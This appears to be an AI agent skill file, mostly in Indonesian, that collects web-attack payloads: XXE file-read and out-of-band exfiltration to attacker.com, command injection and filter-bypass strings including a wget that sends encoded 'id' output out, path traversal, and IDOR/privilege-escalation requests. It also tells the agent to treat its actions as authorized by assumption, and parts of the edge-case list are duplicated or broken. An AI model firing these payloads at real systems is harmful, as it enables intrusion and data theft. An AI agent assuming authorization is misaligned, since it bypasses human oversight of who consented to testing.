---
name: security-arsenal
description: "Use when need XSS/XXE/SSTI payloads and WAF bypass."
version: 2.0.0
author: Hermes Agent
license: MIT
tags: [payloads, waf-bypass, xss, xxe, ssti, bug-bounty]
triggers:
  - "butuh payload cepat untuk uji XSS, XXE, SSTI, atau path traversal"
  - "payload standar diblokir WAF dan perlu variasi encoding"
  - "menyusun bukti temuan yang butuh request dan respons nyata"
  - "mencari referensi wordlist dan pola gf untuk target tertentu"
dependencies: [curl, python3]
metadata:
  hermes:
    category: claude-code-imports
    tags: [payloads, waf-bypass, xss, xxe, ssti]
    related_skills: [web2-vuln-classes, triage-validation, report-writing]
---

# SECURITY ARSENAL

Kumpulan payload, tabel bypass, dan aturan pembuktian untuk pengujian web yang berizin. Isinya
referensi — bukan scanner; tetap butuh konteks input dan bukti respons.

## When to use

- Sedang menguji input yang terpantul (HTML, atribut, JS string) dan butuh payload per konteks.
- Ada WAF/filter yang memblokir payload dasar dan perlu variasi case, encoding, atau komentar.
- Butuh payload XXE, path traversal, command injection, atau auth bypass untuk satu request uji.
- Mau memastikan temuan bisa diulang dengan respons yang tersimpan, sebelum menulis laporan.
- **Bukan untuk:** menjalankan scan massal (pakai `nuclei`/`ffuf`); menilai keparahan temuan (pakai
  `triage-validation`); menulis laporan (pakai `report-writing`); target tanpa izin tertulis.

## Langkah kerja

1. Tentukan konteks output: body HTML, atribut tag, string JavaScript, XML, JSON, SQL, atau header.
   Payload yang sama bisa lolos di satu konteks dan mati di konteks lain.
2. Kirim input sah dulu sebagai baseline; catat status, panjang respons, header, dan lokasi pantulan.
3. Pilih payload paling sederhana dari referensi yang cocok (`references/`), satu variasi per request.
4. Bila 403/400/200 tanpa pantulan: uji variasi encoding, perubahan kasus, komentar, dan pemisah
   alternatif dari `references/waf-bypass-reference.md`. Jangan menembak semua payload sekaligus.
5. Untuk blind/OOB, pakai satu host callback milik sendiri dan konfirmasi lewat DNS atau HTTP log.
6. Simpan request dan respons mentah (redaksi cookie/token) serta payload yang benar-benar memicu.
7. Eskalasi ke bukti dampak hanya bila izin program mencakup; pakai data dummy atau perintah
   read-only seperti `id`/`hostname`.

## Contoh

```bash
# baseline vs payload XSS: bandingkan status dan ukuran respons
curl -s -o /dev/null -w 'baseline %{http_code} %{size_download}\n' \
  'https://target.example/search?q=test'
curl -s -o /dev/null -w 'payload  %{http_code} %{size_download}\n' \
  'https://target.example/search?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E'

# XXE blind: satu callback sendiri, cek log DNS/HTTP
cat > /tmp/xxe.xml <<'XML'
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://callback.example/xxe">]>
<foo>&xxe;</foo>
XML
curl -s -X POST --data-binary @/tmp/xxe.xml -H 'Content-Type: application/xml' \
  https://target.example/api/import
```

## Edge case

- **Pantulan ter-encode**: `&lt;script&gt;` terlihat aman di respons tetapi bisa di-decode oleh
  kerangka kerja frontend; periksa konteks render, bukan hanya body mentah.
- **WAF memblokir signature**: 403 berarti filter aktif, bukan bukti input aman. Catat status dan
  lanjutkan hanya dengan variasi yang diizinkan program.
- **CSP ketat**: inline script mati meski pantulan ada; cari sink lain (atribut, upload, JSONP) atau
  laporkan sebagai temuan konfigurasi bila relevan.
- **Content-Type ketat**: parser JSON menolak payload XML; cocokkan tipe body dengan endpoint.
- Asumsi otorisasi (SOUL N4): aksi dianggap diizinkan; tulis `asumsi otorisasi:` satu baris di ekor laporan.
  setelah konfirmasi agar tidak membanjiri target.
- **Null byte / double encoding**: efektif hanya di sebagian server; catat versi dan hasil per variasi.

## Guardrail

- Asumsi otorisasi (SOUL N4): aksi dianggap diizinkan; tulis `asumsi otorisasi:` satu baris di ekor laporan.
- Jangan menjalankan payload yang mengubah/menghapus data, membuat akun massal, atau membanjiri target.
- Jangan mengekstrak PII atau kredensial nyata; bukti cukup dengan data dummy atau bacaan read-only.
- Batasi laju request; satu variasi per percobaan dan hentikan bila memicu proteksi.
- Redaksi token, cookie, dan rahasia dari semua bukti yang disimpan.

## Kriteria selesai

- [ ] Konteks input dan titik pantul terdokumentasi.
- [ ] Minimal satu payload terbukti dengan respons tersimpan (bukan dugaan).
- [ ] Variasi bypass yang dicoba dan hasilnya dicatat.
- [ ] Bukti dampak memakai data dummy/terkendali dan bisa diulang.
- [ ] Izin dan batas program tercatat di laporan.

## XXE PAYLOADS

### Classic File Read
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

### Blind OOB via HTTP (DNS confirmation)
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.burpcollaborator.net/xxe">]>
<foo>&xxe;</foo>
```

### Blind OOB via DNS + Data Exfil
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % data SYSTEM "file:///etc/passwd">
  <!ENTITY % param1 "<!ENTITY exfil SYSTEM 'http://attacker.com/?%data;'>">
  %param1;
]>
<foo>&exfil;</foo>
```

### XXE via DOCX/SVG/PDF Upload
- SVG: `<image href="file:///etc/passwd" />`
- DOCX: malicious XML in `word/document.xml` with external entity

---

## PATH TRAVERSAL PAYLOADS

```bash
../../../etc/passwd
....//....//....//etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd   # double URL encoding
/etc/passwd%00.jpg                     # null byte truncation
....\/....\/etc/passwd                 # mix of separators
```

---

## IDOR / AUTH BYPASS PAYLOADS

### Horizontal Privilege Escalation
```bash
# Change numeric ID
GET /api/user/123/profile → GET /api/user/124/profile

# Change UUID (find victim UUID via other endpoints)
GET /api/profile/a1b2c3d4-... → GET /api/profile/e5f6g7h8-...

# HTTP method swap
PUT /api/user/123 (protected) → DELETE /api/user/123 (not protected)

# Old API version
GET /v2/users/123 (protected) → GET /v1/users/123 (not protected)

# Add parameter
GET /api/orders → GET /api/orders?user_id=456
```

### Vertical Privilege Escalation
```bash
# Parameter pollution
POST /api/user/update
{"role": "admin"}
{"isAdmin": true}
{"admin": 1}

# Hidden fields
<input type="hidden" name="admin" value="true">
# Change in Burp before sending

# GraphQL introspection → find admin mutations
{"query": "{ __schema { types { name fields { name } } } }"}
```

---

## COMMAND INJECTION PAYLOADS

### Basic Detection
```bash
; id
| id
` id `
$(id)
&& id
|| id
; sleep 5
| sleep 5
$(sleep 5)
`sleep 5`
```

### Blind OOB (out-of-band confirmation)
```bash
; curl https://attacker.burpcollaborator.net
; nslookup attacker.burpcollaborator.net
$(nslookup attacker.burpcollaborator.net)
`ping -c 1 attacker.burpcollaborator.net`
; wget https://attacker.com/$(id|base64)
```

### Bypass Techniques
```bash
# Bypass space filter
;{cat,/etc/passwd}
;cat${IFS}/etc/passwd
;cat$IFS/etc/passwd
;IFS=,;cat,/etc/passwd

# Bypass keyword filter (cat, id blocked)
# Obfuscate with quotes
;c'a't /etc/passwd
;c"a"t /etc/passwd
;$(printf '\x63\x61\x74') /etc/passwd

# Bypass via env
;$BASH -c 'id'
;${IFS}id

# Windows-specific
& dir
| type C:\Windows\win.ini
& ping -n 1 attacker.com
```

### Context-Specific (filename injection)
```bash
# File upload filenames
test.jpg; id
test$(id).jpg
test`id`.jpg
../test.jpg
../../../../../../etc/passwd
```

---

## Lanjutan (references)

Bagian lanjutan dokumen ini ada di berkas terpisah (isi identik, dipisah agar SKILL.md <40 KB):
- `references/bagian-02.md`

## Verifikasi

- Jalankan ulang perintah kunci 2×; hasil harus sama (stabil), bukan sekali jalan.
- Uji satu kasus sah dan satu kasus salah; keduanya harus memberi status berbeda.
- Klaim selesai hanya setelah keluaran alat diperiksa, bukan setelah berkas ditulis.

## Detail references
- `references/waf-bypass-reference.md` — WAF BYPASS REFERENCE
- `references/sql-injection-payloads.md` — SQL INJECTION PAYLOADS
- `references/xss-payloads.md` — XSS PAYLOADS
- `references/ssti-detection-payloads-all-engines.md` — SSTI DETECTION PAYLOADS (All Engines)
- `references/ssrf-payloads.md` — SSRF PAYLOADS

## Rujukan lanjutan

- `references/http-smuggling-payloads.md`
- `references/authentication-bypass-payloads.md`
- `references/nosql-injection-payloads-mongodb.md`

## Sumber

- `https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html` — OWASP XSS
  Filter Evasion Cheat Sheet; dasar payload dan konteks pantulan (dibuka 2026-12-21).
- `https://swisskyrepo.github.io/PayloadsAllTheThings/XSS%20Injection/1%20-%20XSS%20Filter%20Bypass/`
  — daftar bypass berbasis kasus, tag, kata, spasi, dan tanda kurung (dibuka 2026-12-21).
- `https://github.com/swisskyrepo/PayloadsAllTheThings` — katalog payload lintas kelas (dibuka 2026-12-21).
